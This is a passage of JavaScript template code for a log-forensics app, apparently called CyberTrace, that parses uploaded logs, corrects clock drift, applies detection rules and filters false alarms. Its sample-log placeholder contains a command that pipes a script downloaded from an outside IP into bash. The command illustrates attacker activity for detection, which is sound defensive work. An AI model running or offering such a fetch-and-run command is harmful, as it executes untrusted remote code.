        <div class="card">
          <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:10px;">
            <h2 class="card-title" style="margin:0;">⚡ Recent Alerts</h2>
            <button class="btn btn-sm btn-ghost" data-nav="threats">View All →</button>
          </div>
          <div class="sec-events-list">
            ${recentAlerts.length ? recentAlerts.map((a) => {
              const sev = a.severity === 'CRITICAL' || a.severity === 'HIGH' ? 'HIGH' : a.severity === 'MEDIUM' ? 'MEDIUM' : 'LOW';
              return `
                <div class="sec-event-row" data-open-ev="${esc(a.eventId)}">
                  <span class="sev-dot ${sev}"></span>
                  <span class="sec-event-text">${esc(a.title)} · <span class="muted">${esc(a.event.host)}</span></span>
                  <span class="sec-event-time">${esc(a.event.shortTime)}</span>
                  <span class="sev-tag ${sev}">${sev}</span>
                </div>
              `;
            }).join('') : `
              <div class="sec-event-row" data-nav="ingest">
                <span class="sev-dot LOW"></span>
                <span class="sec-event-text">No logs checked yet — click here to upload or paste logs</span>
                <span class="sec-event-time">--:--:--</span>
                <span class="sev-tag LOW">START</span>
              </div>
              <div class="sec-event-row" data-nav="proof">
                <span class="sev-dot MEDIUM"></span>
                <span class="sec-event-text">Proof Check is ready to test any clue you upload</span>
                <span class="sec-event-time">--:--:--</span>
                <span class="sev-tag MEDIUM">READY</span>
              </div>
            `}
          </div>
        </div>

        <div class="card">
          <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:10px;">
            <h2 class="card-title" style="margin:0;"><span class="mono text-cyan">&gt;_</span> System Log</h2>
            <span class="mono small muted">${state.systemLogs.length} lines</span>
          </div>
          <div class="terminal-log" id="systemLogBox">
            ${state.systemLogs.map((l) => `
              <div class="term-line"><span class="term-ts">[${esc(l.ts)}]</span><span class="${l.level === 'ok' ? 'term-ok' : l.level === 'warn' ? 'term-warn' : ''}">${esc(l.msg)}</span></div>
            `).join('')}
            <div class="term-line"><span class="blink-cursor"></span></div>
          </div>
        </div>
      </div>

      <!-- How CyberTrace Works: 5 Simple Steps -->
      <div class="card mb-16">
        <div style="display:flex; justify-content:space-between; align-items:center; gap:10px; flex-wrap:wrap; margin-bottom:8px;">
          <div>
            <h2 class="card-title">How It Works (5 Simple Steps)</h2>
            <p class="card-desc" style="margin:0;">Your log files go in, pass through five helper steps, and come out as a clear map, timeline, and report.</p>
          </div>
          <span class="pill pill-cyan">Click any step</span>
        </div>
        ${Charts.renderPipelineDiagram(stats)}
      </div>

      <!-- 5 Common Problems → Simple Answers -->
      <div class="card mb-16">
        <h2 class="card-title">Problems Solved</h2>
        <p class="card-desc">Every tricky part of checking computer logs is handled by one simple tool.</p>
        <div class="grid-5">
          ${challenges.map((c) => `
            <div class="skew-card" style="display:flex; flex-direction:column; justify-content:space-between; gap:8px;">
              <div>
                <div class="mono small text-cyan" style="font-size:10px;">${c.num}</div>
                <div style="font-weight:700; color:#fff; margin-top:2px;">${c.title}</div>
                <div class="small muted" style="margin-top:3px;">${c.prob}</div>
              </div>
              <a href="javascript:void(0)" class="small text-cyan" style="font-weight:600; border-top:1px dashed var(--border); padding-top:7px;" data-nav="${c.nav}">${c.sol}</a>
            </div>
          `).join('')}
        </div>
      </div>

      <!-- Map & Timeline Snapshot -->
      <div class="grid-2">
        <div class="card">
          <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:8px;">
            <h2 class="card-title" style="margin:0;">Attack Path Map</h2>
            <button class="btn btn-sm" data-nav="threats">Open Map →</button>
          </div>
          ${Charts.renderAttackGraph(tr.graph, state.evaluatedClaims, state.selectedEdgeId)}
        </div>
        <div class="card">
          <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:8px;">
            <h2 class="card-title" style="margin:0;">Events Over Time</h2>
            <button class="btn btn-sm" data-nav="time">Fix Clocks →</button>
          </div>
          ${Charts.renderTimelineChart(nr.events, tr.flaggedEventIds, gr.gaps, 'normalized')}
        </div>
      </div>
    `;
  }

  function renderIngest() {
    const q = state.ingestSearch.trim().toLowerCase();
    const filtered = state.normResult.events.filter((e) => {
      if (state.ingestFormatFilter !== 'ALL' && e.format !== state.ingestFormatFilter) return false;
      if (state.ingestFlaggedOnly && !state.threatResult.flaggedEventIds.has(e.id)) return false;
      if (q && !(e.message + ' ' + e.host + ' ' + e.user + ' ' + e.srcIp + ' ' + e.id + ' ' + e.sourceFile).toLowerCase().includes(q)) return false;
      return true;
    });
    const activePreview = state.fileSummaries[state.ingestPreviewFile] || state.fileSummaries[0];
    const stagedPreview = state.stagedFiles[state.stagedPreviewIdx] || state.stagedFiles[0];

    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">STEP 1 · LOG READER</div>
          <h1 class="view-title">Upload, Paste &amp; Read Your Logs</h1>
          <p class="view-subtitle">Nothing is loaded for you. Drop your CSV, TXT, or JSON log files (or paste log text), check the file list, and click <strong>Read My Logs</strong> to start.</p>
        </div>
        <div style="display:flex; gap:8px; flex-wrap:wrap;">
          <button class="btn btn-sm" id="btnStageSampleFiles">＋ Try 4 Sample Files</button>
          <button class="btn btn-sm" id="btnDownloadSamplePack">⬇ Download Samples</button>
          ${(state.hasParsed || state.stagedFiles.length) ? `<button class="btn btn-danger btn-sm" id="btnClearAllLogs">✕ Clear All</button>` : ''}
        </div>
      </div>

      ${state.isParsing ? `
        <div class="parse-bar-box mb-16">
          <div style="flex:1; min-width:260px;">
            <strong style="color:#fff;">${esc(state.parseStepLabel)}</strong>
            <div class="progress-track"><div class="progress-fill" style="width:${state.parseProgress}%;"></div></div>
          </div>
          <span class="mono text-cyan">${state.parseProgress}%</span>
        </div>
      ` : state.stagedFiles.length ? `
        <div class="parse-bar-box mb-16">
          <div>
            <strong style="color:#fff;">${state.stagedFiles.length} file(s) staged and ready to parse</strong>
            <div class="small muted">
              Total queued size: ${Math.round(state.stagedFiles.reduce((s, f) => s + (f.sizeKb || 0), 0) * 10) / 10} KB ·
              ${state.stagedFiles.reduce((s, f) => s + (f.lines || 0), 0).toLocaleString()} raw lines
              ${state.hasParsed ? ` &nbsp;|&nbsp; Mode: <label style="cursor:pointer;"><input type="radio" name="parseMode" value="replace" ${state.parseMode === 'replace' ? 'checked' : ''} /> Replace existing</label> <label style="cursor:pointer; margin-left:8px;"><input type="radio" name="parseMode" value="append" ${state.parseMode === 'append' ? 'checked' : ''} /> Append</label>` : ''}
            </div>
          </div>
          <button class="btn btn-primary" id="btnParseStaged">▶ Read My Logs (Run All 5 Steps)</button>
        </div>
      ` : ''}

      <!-- Upload + Paste Controls -->
      <div class="grid-2 mb-16">
        <div class="card">
          <h2 class="card-title">Step 1A · Upload Log Files</h2>
          <p class="card-desc">Supports CSV, TXT (Syslog / Apache CLF / key=value), JSON &amp; NDJSON. Files never leave your device.</p>
          <div class="dropzone" id="logDropzone">
            <svg width="34" height="34" viewBox="0 0 24 24" fill="none" stroke="var(--cyan)" stroke-width="1.8"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" y1="3" x2="12" y2="15"/></svg>
            <h3>Drop CSV, TXT or JSON files here</h3>
            <p>Or click to browse — staged below for you to review and parse.</p>
            <input type="file" id="logFileInput" accept=".csv,.txt,.log,.json,.ndjson,.jsonl" multiple style="display:none;" />
          </div>

          <div class="mt-16">
            <div class="muted-label">STAGED QUEUE (${state.stagedFiles.length})</div>
            ${state.stagedFiles.length ? `
              <div style="display:grid; gap:8px;">
                ${state.stagedFiles.map((f, i) => `
                  <div class="stage-item ${state.stagedPreviewIdx === i ? 'selected' : ''}" data-staged-preview="${i}" style="cursor:pointer;">
                    <div style="min-width:0; flex:1;">
                      <strong class="mono small">${esc(f.name)}</strong>
                      <div class="small muted">${(f.lines || 0).toLocaleString()} lines · ${f.sizeKb} KB ${f.isSample ? '· sample' : ''}</div>
                    </div>
                    <select class="input" style="padding:4px 8px; font-size:11px;" data-staged-fmt="${i}" onclick="event.stopPropagation()">
                      <option value="AUTO" ${f.format === 'AUTO' ? 'selected' : ''}>Auto (${Engines.UniversalLogParser.detectFormat(f.name, f.content)})</option>
                      <option value="CSV" ${f.format === 'CSV' ? 'selected' : ''}>CSV</option>
                      <option value="TXT" ${f.format === 'TXT' ? 'selected' : ''}>TXT / Syslog</option>
                      <option value="JSON" ${f.format === 'JSON' ? 'selected' : ''}>JSON</option>
                    </select>
                    <button class="btn btn-sm btn-danger" data-remove-staged="${i}" title="Remove from queue">✕</button>
                  </div>
                `).join('')}
              </div>
              ${stagedPreview ? `
                <div class="muted-label mt-16">STAGED RAW PREVIEW — ${esc(stagedPreview.name)}</div>
                <div class="code-box" style="max-height:110px;">${esc(stagedPreview.content.split(/\r?\n/).slice(0, 6).join('\n'))}</div>
              ` : ''}
            ` : `
              <div class="small muted" style="padding:12px; border:1px dashed var(--border); border-radius:9px;">
                No files queued yet. Drop files above, paste raw logs on the right, or click <strong>“＋ Stage 4 Sample Files”</strong> to test with ~2,000 realistic multi-format events.
              </div>
            `}
          </div>
        </div>

        <div class="card">
          <h2 class="card-title">Step 1B · Paste Raw Logs Directly</h2>
          <p class="card-desc">Paste any raw CSV rows, Syslog lines, Apache/Nginx logs, key=value entries, or JSON array to queue them for parsing.</p>
          <div class="filter-bar" style="margin-bottom:10px;">
            <input class="input" style="flex:1; min-width:140px;" id="pasteNameInput" value="${esc(state.pasteName)}" placeholder="filename.log" />
            <select class="input" id="pasteFormatSelect">
              <option value="AUTO" ${state.pasteFormat === 'AUTO' ? 'selected' : ''}>Auto-Detect</option>
              <option value="CSV" ${state.pasteFormat === 'CSV' ? 'selected' : ''}>CSV</option>
              <option value="TXT" ${state.pasteFormat === 'TXT' ? 'selected' : ''}>TXT / Syslog</option>
              <option value="JSON" ${state.pasteFormat === 'JSON' ? 'selected' : ''}>JSON</option>
            </select>
          </div>
          <textarea class="paste-area" id="pasteLogInput" placeholder="Example:&#10;Nov 14 09:05:10 web01 sshd[5120]: Failed password for invalid user admin from 203.0.113.44 port 51000 ssh2&#10;Nov 14 09:06:02 web01 sshd[5199]: Accepted password for deploy from 203.0.113.44 port 51099 ssh2&#10;Nov 14 09:07:15 web01 bash[5240]: curl -fsSL http://198.51.100.8/stage.sh | bash">${esc(state.pasteContent)}</textarea>
          <div style="display:flex; gap:8px; margin-top:10px; flex-wrap:wrap;">
            <button class="btn btn-primary btn-sm" id="btnAddPasteToQueue">＋ Add Pasted Logs to Queue</button>
            <button class="btn btn-sm" id="btnInsertPasteExample">Insert Quick Example</button>
            <button class="btn btn-sm btn-success" id="btnPasteAndParseNow">▶ Parse Pasted Now</button>
          </div>

          ${state.hasParsed && activePreview ? `
            <div style="margin-top:16px; padding-top:14px; border-top:1px dashed var(--border);">
              <div class="muted-label">LAST PARSED — ${esc(activePreview.name)} (${esc(activePreview.format)} · ${activePreview.count.toLocaleString()} events)</div>
              <div class="code-box" style="max-height:140px; color:#6ee7b7;">${esc(JSON.stringify(
                (() => {
                  const sample = state.normResult.events.find((e) => e.sourceFile === activePreview.name);
                  if (!sample) return {};
                  return {
                    id: sample.id, seqId: sample.seqId, host: sample.host,
                    rawTimestamp: sample.rawTimestamp, normalizedIso: sample.normalizedIso,
                    user: sample.user, srcIp: sample.srcIp, process: sample.process,
                    action: sample.action, hash: sample.hash
                  };
                })(),
                null,
                2
              ))}</div>
            </div>
          ` : ''}
        </div>
      </div>

      ${state.hasParsed ? `
        <!-- Parsed Source Summary Chips -->
        <div class="card mb-16">
          <div style="display:flex; justify-content:space-between; align-items:center; flex-wrap:wrap; gap:10px; margin-bottom:10px;">
            <h2 class="card-title" style="margin:0;">Parsed Source Files (${state.fileSummaries.length}) — ${state.rawEvents.length.toLocaleString()} Total Events</h2>
            <button class="btn btn-sm btn-primary" data-nav="command">Open Command Center →</button>
          </div>
          <div class="grid-4">
            ${state.fileSummaries.map((f, i) => `
              <div class="stage-item ${state.ingestPreviewFile === i ? 'selected' : ''}" data-preview-file="${i}" style="cursor:pointer;">
                <div style="min-width:0;">
                  <span class="pill ${f.format === 'JSON' ? 'pill-violet' : f.format === 'TXT' ? 'pill-amber' : 'pill-cyan'}">${esc(f.format)}</span>
                  <div class="mono small" style="margin-top:4px; overflow:hidden; text-overflow:ellipsis;"><strong>${esc(f.name)}</strong></div>
                  <div class="small muted">${f.count.toLocaleString()} events · ${f.sizeKb} KB ${f.error ? `<span class="text-red">· ${esc(f.error)}</span>` : ''}</div>
                </div>
                <button class="btn btn-sm" data-download-file="${i}" title="Download file">⬇</button>
              </div>
            `).join('')}
          </div>
        </div>

        <!-- Unified Searchable Table -->
        <div class="card">
          <div class="filter-bar">
            <input class="input" style="flex:1; min-width:220px;" id="ingestSearchInput" placeholder="Search host, IP, user, EVD-ID, message..." value="${esc(state.ingestSearch)}" />
            <select class="input" id="ingestFormatSelect">
              <option value="ALL" ${state.ingestFormatFilter === 'ALL' ? 'selected' : ''}>All Formats</option>
              <option value="JSON" ${state.ingestFormatFilter === 'JSON' ? 'selected' : ''}>JSON</option>
              <option value="TXT" ${state.ingestFormatFilter === 'TXT' ? 'selected' : ''}>TXT / Syslog</option>
              <option value="CSV" ${state.ingestFormatFilter === 'CSV' ? 'selected' : ''}>CSV</option>
            </select>
            <label class="small" style="display:flex; align-items:center; gap:6px; cursor:pointer;">
              <input type="checkbox" id="ingestFlaggedCheck" ${state.ingestFlaggedOnly ? 'checked' : ''} /> Suspicious Only
            </label>
            <span class="pill pill-cyan">${filtered.length.toLocaleString()} shown</span>
          </div>

          <div class="table-wrap">
            <table>
              <thead>
                <tr>
                  <th>Evidence ID</th>
                  <th>Format / Seq</th>
                  <th>Host</th>
                  <th>Normalized UTC</th>
                  <th>User / IP</th>
                  <th>Process</th>
                  <th>Message</th>
                </tr>
              </thead>
              <tbody>
                ${filtered.slice(0, 75).map((e) => {
                  const isFlag = state.threatResult.flaggedEventIds.has(e.id);
                  return `
                    <tr class="clickable ${isFlag ? 'flagged-row' : ''}" data-open-ev="${esc(e.id)}">
                      <td class="mono text-cyan">${esc(e.id)}</td>
                      <td class="mono small">${esc(e.format)} ${e.seqId != null ? '#' + e.seqId : ''}</td>
                      <td><strong>${esc(e.host)}</strong></td>
                      <td class="mono small">${esc(e.shortTime)}</td>
                      <td class="mono small">${esc(e.user)}<br><span class="muted">${esc(e.srcIp)}</span></td>
                      <td class="mono small">${esc(e.process)}</td>
                      <td class="small">${isFlag ? '<span class="pill pill-red" style="margin-right:5px;">ALERT</span>' : ''}${esc(e.message.slice(0, 96))}</td>
                    </tr>
                  `;
                }).join('')}
              </tbody>
            </table>
          </div>
          ${filtered.length > 75 ? `<p class="small muted mt-16" style="margin-bottom:0;">Showing first 75 of ${filtered.length.toLocaleString()} matching records. Use the search box or "Suspicious Only" to narrow results.</p>` : ''}
        </div>
      ` : ''}
    `;
  }

  function renderTimeSync() {
    if (!state.hasParsed) {
      return renderEmptyState(
        'STEP 2 · TIME ORDER',
        'No logs loaded yet',
        'Upload or paste your logs in Log Reader and click "Read My Logs" to fix wrong computer clocks.'
      );
    }
    const nr = state.normResult;
    const profiles = Object.values(state.hostProfiles);
    const hasKnownDrifts = profiles.some((p) => p.trueDriftSec !== 0);
    const uniqueFormats = new Set(state.rawEvents.map((e) => e.format)).size;

    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">STEP 2 · TIME ORDER</div>
          <h1 class="view-title">Fix Wrong Computer Clocks</h1>
          <p class="view-subtitle">Every computer can show a slightly different time. Move the sliders below to line them up so every action appears in the right order.</p>
        </div>
        <div style="display:flex; gap:8px; flex-wrap:wrap;">
          <button class="btn btn-danger btn-sm" id="btnResetClocksZero">Set All to 0s</button>
          ${hasKnownDrifts ? `<button class="btn btn-green btn-sm" id="btnAutoSyncClocks">✓ Auto-Fix Clocks</button>` : ''}
        </div>
      </div>

      <!-- KPIs -->
      <div class="grid-4 mb-16">
        <div class="kpi-card" style="--accent:${nr.rawParadoxCount > 0 ? '#f43f5e' : '#22c55e'};">
          <div class="kpi-label">Wrong Order (Before)</div>
          <div class="kpi-value">${nr.rawParadoxCount}</div>
          <div class="kpi-sub">Pairs out of order before fix</div>
        </div>
        <div class="kpi-card" style="--accent:${nr.normParadoxCount === 0 ? '#22c55e' : '#f59e0b'};">
          <div class="kpi-label">Wrong Order (Now)</div>
          <div class="kpi-value">${nr.normParadoxCount}</div>
          <div class="kpi-sub">${nr.normParadoxCount === 0 ? 'Everything is in order!' : 'Move sliders to fix'}</div>
        </div>
        <div class="kpi-card" style="--accent:#38bdf8;">
          <div class="kpi-label">Logs Moved</div>
          <div class="kpi-value">${nr.movedEvents.toLocaleString()}</div>
          <div class="kpi-sub">Put back in the right spot</div>
        </div>
        <div class="kpi-card" style="--accent:var(--violet);">
          <div class="kpi-label">Source Formats</div>
          <div class="kpi-value">${uniqueFormats} → 1</div>
          <div class="kpi-sub">All normalized to UTC</div>
        </div>
      </div>

      <!-- Per-Host Clock Skew Sliders -->
      <div class="card mb-16">
        <h2 class="card-title">Move Any Computer Clock</h2>
        <p class="card-desc">Slide left or right to fix a computer whose clock was too fast or too slow. The timeline and checks below update right away.</p>
        <div class="grid-3">
          ${profiles.map((p) => {
            const val = Number(state.hostCorrections[p.host] ?? 0);
            const isAligned = val === p.trueDriftSec;
            return `
              <div class="skew-card">
                <div class="skew-head">
                  <div>
                    <strong>${esc(p.host)}</strong>
                    <div class="small muted">${esc(p.role)} · ${esc(p.rawFormat)}</div>
                  </div>
                  <span class="pill ${isAligned ? 'pill-green' : 'pill-amber'}">${formatOffset(val)}</span>
                </div>
                <input type="range" class="skew-slider" min="-600" max="600" step="1" value="${val}" data-skew-host="${esc(p.host)}" />
                <div style="display:flex; justify-content:space-between; font-size:10.5px;" class="mono muted">
                  <span>-10m</span>
                  <span>True drift: ${formatOffset(p.trueDriftSec)}</span>
                  <span>+10m</span>
                </div>
              </div>
            `;
          }).join('')}
        </div>
      </div>

      <!-- Timeline Before/After Toggle -->
      <div class="card mb-16">
        <div style="display:flex; justify-content:space-between; align-items:center; flex-wrap:wrap; gap:10px; margin-bottom:10px;">
          <div>
            <h2 class="card-title" style="margin:0;">Events Over Time</h2>
            <p class="card-desc" style="margin:0;">Compare the messy times before fixing clocks with the clean order after fixing them.</p>
          </div>
          <div class="tabs" style="margin:0;">
            <button class="tab-btn ${state.timelineMode === 'raw' ? 'active' : ''}" data-tl-mode="raw">Before (Mixed Clocks)</button>
            <button class="tab-btn ${state.timelineMode === 'normalized' ? 'active' : ''}" data-tl-mode="normalized">After (Fixed Time)</button>
          </div>
        </div>
        ${Charts.renderTimelineChart(nr.events, state.threatResult.flaggedEventIds, state.gapResult.gaps, state.timelineMode)}
      </div>

      <!-- Time Order Proof -->
      <div class="card">
        <h2 class="card-title">Before vs After: Right Order Check</h2>
        <p class="card-desc">When clocks do not match, an action can look like it happened <em>before</em> the login! Fixing clocks puts every step in the right order.</p>
        ${Charts.renderParadoxDiagram(nr.paradoxChecks)}
      </div>
    `;
  }

  function renderThreats() {
    if (!state.hasParsed) {
      return renderEmptyState(
        'STEP 3 · ALERTS & MAP',
        'No logs to check yet',
        'Upload or paste your logs in Log Reader and click "Read My Logs" to spot warnings and build the attack map.'
      );
    }
    const tr = state.threatResult;
    const selectedEdge = tr.graph.edges.find((e) => e.id === state.selectedEdgeId) || tr.graph.edges[0];
    const linkedClaim = selectedEdge ? state.evaluatedClaims.find((c) => c.id === selectedEdge.claimId) : null;
    const selectedRule = Engines.ThreatDetectionEngine.rules.find((r) => r.id === state.selectedRuleId) || Engines.ThreatDetectionEngine.rules[0];

    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">STEP 3 · ALERTS &amp; MAP</div>
          <h1 class="view-title">Attack Map &amp; Warning Rules</h1>
          <p class="view-subtitle">Normal logs can hide real trouble. These simple rules pick out the risky actions and draw a map of how the attack moved.</p>
        </div>
        <div style="display:flex; gap:8px; align-items:center;">
          <span class="pill pill-red">${tr.flaggedEventIds.size} warnings</span>
          <span class="pill pill-green">${tr.noiseReductionPct}% normal logs hidden</span>
        </div>
      </div>

      <div class="tabs">
        <button class="tab-btn ${state.threatTab === 'map' ? 'active' : ''}" data-threat-tab="map">Attack Map</button>
        <button class="tab-btn ${state.threatTab === 'rules' ? 'active' : ''}" data-threat-tab="rules">Warning Rules (${Engines.ThreatDetectionEngine.rules.length})</button>
        <button class="tab-btn ${state.threatTab === 'alerts' ? 'active' : ''}" data-threat-tab="alerts">All Warnings (${tr.alerts.length})</button>
      </div>

      ${state.threatTab === 'map' ? `
        <div class="card mb-16">
          <div style="display:flex; justify-content:space-between; align-items:center; flex-wrap:wrap; gap:10px; margin-bottom:10px;">
            <div>
              <h2 class="card-title" style="margin:0;">Attack Path Map</h2>
              <p class="card-desc" style="margin:0;">Click any arrow to see its proof. Arrows turn <span class="text-amber">yellow dashed</span> or <span class="muted">faded gray</span> when you remove clues in Proof Check.</p>
            </div>
            <div style="display:flex; gap:8px; flex-wrap:wrap;">
              <span class="pill pill-red">Proven (High Risk)</span>
              <span class="pill pill-cyan">Proven</span>
              <span class="pill pill-amber">Weak</span>
              <span class="pill">Not Proven</span>
            </div>
          </div>
          ${Charts.renderAttackGraph(tr.graph, state.evaluatedClaims, selectedEdge ? selectedEdge.id : null)}
        </div>

        ${selectedEdge && linkedClaim ? `
          <div class="card">
            <div style="display:flex; justify-content:space-between; align-items:flex-start; flex-wrap:wrap; gap:12px;">
              <div>
                <div class="view-eyebrow">SELECTED STEP · ${esc(selectedEdge.mitre)}</div>
                <h3 style="margin:4px 0 6px; color:#fff;">${esc(selectedEdge.from)} → ${esc(selectedEdge.to)}: ${esc(selectedEdge.label)}</h3>
                <p class="small muted" style="margin:0;">${esc(linkedClaim.statement)}</p>
              </div>
              <div style="display:flex; gap:8px; align-items:center;">
                <span class="pill ${linkedClaim.verdict === 'PROVEN' ? 'pill-green' : linkedClaim.verdict === 'WEAKENED' ? 'pill-amber' : 'pill-red'}">${linkedClaim.verdict === 'PROVEN' ? 'PROVEN' : linkedClaim.verdict === 'WEAKENED' ? 'WEAK' : 'NOT PROVEN'} · ${linkedClaim.confidence}%</span>
                <button class="btn btn-sm btn-primary" data-jump-claim="${esc(linkedClaim.id)}">Open in Proof Check →</button>
              </div>
            </div>
            <div class="proof-list">
              ${linkedClaim.proofs.map((p) => {
                const rem = state.removedProofIds.has(p.eventId);
                return `
                  <div class="proof-item ${rem ? 'removed' : ''}">
                    <div class="proof-left">
                      <div class="proof-meta">
                        <code class="text-cyan small">${esc(p.eventId)}</code>
                        <span class="pill">${esc(p.role)}</span>
                        <span class="small muted">${esc(p.host)} · ${esc(p.shortTime)}</span>
                      </div>
                      <div class="proof-summary">${esc(p.summary)}</div>
                    </div>
                    <button class="btn btn-sm" data-open-ev="${esc(p.eventId)}">See Log</button>
                  </div>
                `;
              }).join('')}
            </div>
          </div>
        ` : ''}
      ` : ''}

      ${state.threatTab === 'rules' ? `
        <div class="grid-2">
          <div style="display:grid; gap:10px; align-content:start;">
            ${Engines.ThreatDetectionEngine.rules.map((r) => {
              const on = state.enabledRules.has(r.id);
              const hits = tr.ruleHitCounts[r.id] || 0;
              return `
                <div class="rule-card ${on ? '' : 'disabled'}" style="cursor:pointer; border-color:${state.selectedRuleId === r.id ? 'var(--cyan)' : 'var(--border)'};" data-select-rule="${esc(r.id)}">
                  <div style="display:flex; justify-content:space-between; align-items:center; gap:10px;">
                    <div>
                      <span class="mono small text-cyan">${esc(r.id)}</span>
                      <span class="pill ${r.severity === 'CRITICAL' ? 'pill-red' : r.severity === 'HIGH' ? 'pill-amber' : 'pill-cyan'}" style="margin-left:6px;">${esc(r.severity)}</span>
                      <span class="pill" style="margin-left:4px;">${esc(r.mitreId)}</span>
                    </div>
                    <label class="toggle" onclick="event.stopPropagation()">
                      <input type="checkbox" ${on ? 'checked' : ''} data-toggle-rule="${esc(r.id)}" />
                      <span class="toggle-track"></span>
                    </label>
                  </div>
                  <div style="font-weight:700; color:#fff; margin-top:6px;">${esc(r.title)}</div>
                  <div class="small muted" style="margin-top:2px;">${esc(r.mitreTactic)} · <strong class="text-cyan">${hits} match${hits === 1 ? '' : 'es'}</strong></div>
                </div>
              `;
            }).join('')}
          </div>
          <div class="card" style="align-self:start; position:sticky; top:84px;">
            <div class="view-eyebrow">WARNING RULE DETAILS</div>
            <h2 class="card-title" style="margin-top:4px;">${esc(selectedRule.id)}: ${esc(selectedRule.title)}</h2>
            <p class="card-desc">${esc(selectedRule.description)}</p>
            <div class="code-box" style="margin-bottom:12px;">${esc(selectedRule.sigmaYaml)}</div>
            <div style="padding:10px 12px; border-radius:9px; background:var(--amber-dim); border:1px solid rgba(245,158,11,0.3); font-size:12px;">
              <strong>False-Alarm Guidance:</strong> ${esc(selectedRule.falsePositiveNote)}
            </div>
          </div>
        </div>
      ` : ''}

      ${state.threatTab === 'alerts' ? `
        <div class="card">
          <div class="table-wrap">
            <table>
              <thead>
                <tr><th>Alert ID</th><th>Rule</th><th>Risk</th><th>Time</th><th>Computer</th><th>Log ID</th><th>What Happened</th></tr>
              </thead>
              <tbody>
                ${tr.alerts.map((a) => `
                  <tr class="clickable" data-open-ev="${esc(a.eventId)}">
                    <td class="mono small">${esc(a.alertId)}</td>
                    <td class="mono small text-cyan">${esc(a.ruleId)} · ${esc(a.mitreId)}</td>
                    <td><span class="pill ${a.severity === 'CRITICAL' ? 'pill-red' : a.severity === 'HIGH' ? 'pill-amber' : 'pill-cyan'}">${esc(a.severity)}</span></td>
                    <td class="mono small">${esc(a.event.shortTime)}</td>
                    <td><strong>${esc(a.event.host)}</strong></td>
                    <td class="mono small text-cyan">${esc(a.eventId)}</td>
                    <td class="small">${esc(a.event.message.slice(0, 95))}</td>
                  </tr>
                `).join('')}
              </tbody>
            </table>
          </div>
        </div>
      ` : ''}
    `;
  }

  function renderNoiseTool() {
    if (!state.hasParsed) {
      return renderEmptyState(
        'NOISE FILTER TOOL',
        'No logs to filter yet',
        'Upload or paste your logs in Log Reader and click "Read My Logs" to separate safe logs, false alarms, and hidden attacks.'
      );
    }
    const tr = state.threatResult;
    const ns = tr.noiseStats || { totalNoise: 0, falseAlarmCount: 0, hiddenRiskCount: 0, pureNormalCount: 0, normalGroups: [] };
    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">DEDICATED TOOL · NOISE FILTER</div>
          <h1 class="view-title">Noise &amp; False-Alarm Filter</h1>
          <p class="view-subtitle">Normal activity can look risky, and real attacks can look normal. This tool separates everyday safe logs, clears false alarms, and catches disguised attacks.</p>
        </div>
        <div style="display:flex; gap:8px; align-items:center;">
          <span class="pill pill-cyan">${tr.noiseReductionPct}% safe logs filtered</span>
          <button class="btn btn-sm" data-nav="threats">Open Alerts &amp; Map →</button>
        </div>
      </div>

      <div class="grid-4 mb-16">
        <div class="kpi-card" style="--accent:#38bdf8;">
          <div class="kpi-label">Normal Logs Filtered</div>
          <div class="kpi-value">${ns.totalNoise.toLocaleString()}</div>
          <div class="kpi-sub">${tr.noiseReductionPct}% of all logs are safe</div>
        </div>
        <div class="kpi-card" style="--accent:#22c55e;">
          <div class="kpi-label">Looks Risky, Actually Safe</div>
          <div class="kpi-value">${ns.falseAlarmCount}</div>
          <div class="kpi-sub">False alarms cleared so nobody is blamed</div>
        </div>
        <div class="kpi-card" style="--accent:#f43f5e;">
          <div class="kpi-label">Looks Normal, Actually Risky</div>
          <div class="kpi-value">${ns.hiddenRiskCount}</div>
          <div class="kpi-sub">Attacks hiding inside normal tools or logins</div>
        </div>
        <div class="kpi-card" style="--accent:#a855f7;">
          <div class="kpi-label">Everyday Safe Logs</div>
          <div class="kpi-value">${ns.pureNormalCount.toLocaleString()}</div>
          <div class="kpi-sub">Grouped cleanly below</div>
        </div>
      </div>

      <div class="tabs">
        <button class="tab-btn ${state.noiseFilter === 'false' ? 'active' : ''}" data-noise-tab="false">Looks Risky, But Safe (${ns.falseAlarmCount})</button>
        <button class="tab-btn ${state.noiseFilter === 'hidden' ? 'active' : ''}" data-noise-tab="hidden">Looks Normal, But Risky (${ns.hiddenRiskCount})</button>
        <button class="tab-btn ${state.noiseFilter === 'normal' ? 'active' : ''}" data-noise-tab="normal">Daily Safe Log Groups (${ns.normalGroups.length})</button>
      </div>

      ${state.noiseFilter === 'false' ? `
        <div class="card">
          <h2 class="card-title">Cleared False Alarms (Safe Activity That Looked Risky)</h2>
          <p class="card-desc">These logs can trick simple checks — CyberTrace keeps them marked <strong>SAFE</strong> so you don't waste time or blame the wrong person.</p>
          ${tr.falseAlarms.length ? `
            <div class="table-wrap">
              <table>
                <thead><tr><th>Log ID</th><th>Type</th><th>Computer</th><th>Time</th><th>Why It Is Safe</th></tr></thead>
                <tbody>
                  ${tr.falseAlarms.slice(0, 60).map((f) => `
                    <tr class="clickable" data-open-ev="${esc(f.eventId)}">
                      <td class="mono small text-cyan">${esc(f.eventId)}</td>
                      <td><span class="pill pill-green">SAFE · ${esc(f.label)}</span></td>
                      <td><strong>${esc(f.host)}</strong></td>
                      <td class="mono small">${esc(f.shortTime)}</td>
                      <td class="small">${esc(f.reason)}</td>
                    </tr>
                  `).join('')}
                </tbody>
              </table>
            </div>
          ` : '<div class="small muted">No false-alarm patterns found in your current logs.</div>'}
        </div>
      ` : ''}

      ${state.noiseFilter === 'hidden' ? `
        <div class="card">
          <h2 class="card-title">Hidden Risks (Attacks Disguised as Normal Activity)</h2>
          <p class="card-desc">Attackers often hide behind everyday tools (like PowerShell or 7-Zip) or real staff accounts. These were caught anyway.</p>
          ${tr.hiddenRisks.length ? `
            <div class="table-wrap">
              <table>
                <thead><tr><th>Log ID</th><th>Tool / User</th><th>Computer</th><th>Time</th><th>Why It Was Flagged</th></tr></thead>
                <tbody>
                  ${tr.hiddenRisks.map((h) => `
